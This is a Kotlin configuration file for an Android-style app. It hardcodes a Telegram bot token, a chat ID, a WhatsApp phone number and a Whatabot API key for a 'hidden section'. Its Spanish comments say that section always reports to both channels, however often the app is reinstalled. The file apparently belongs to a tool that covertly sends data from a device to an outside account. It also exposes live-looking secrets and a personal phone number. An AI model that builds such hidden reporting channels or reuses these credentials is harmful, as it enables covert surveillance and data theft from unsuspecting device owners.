package com.example

/**
 * Credenciales FIJAS por código para la sección OCULTA (la del chip 20s).
 * La oculta envía SIEMPRE a las dos: Telegram y WhatsApp (Whatabot),
 * si ambas están configuradas. Da igual cuántas veces se reinstale.
 */
object FixedCredentials {

    // ===== TELEGRAM =====
    // Token que te da @BotFather
    // Chat ID que te da @userinfobot (solo dígitos)
    const val HIDDEN_TELEGRAM_TOKEN = "9157102626:AAEBiS-CSPgNGS49Gg8-kRUZjXoSn7zsdQA"
    const val HIDDEN_TELEGRAM_CHAT_ID = "9100940328"

    // ===== WHATSAPP (Whatabot) =====
    // Número destino con indicativo, solo dígitos (ej. 573001234567)
    // ApiKey de Whatabot
    const val HIDDEN_WHATSAPP_PHONE = "573005623958"
    const val WHATABOT_API_KEY = "045bb4d6-fc59-4246-ba59"

    fun isValidTelegram(): Boolean =
        !HIDDEN_TELEGRAM_TOKEN.startsWith("PON_AQUI") &&
            !HIDDEN_TELEGRAM_CHAT_ID.startsWith("PON_AQUI")

    fun isValidWhatsApp(): Boolean =
        !HIDDEN_WHATSAPP_PHONE.startsWith("PON_AQUI") &&
            !WHATABOT_API_KEY.startsWith("PON_AQUI")
}
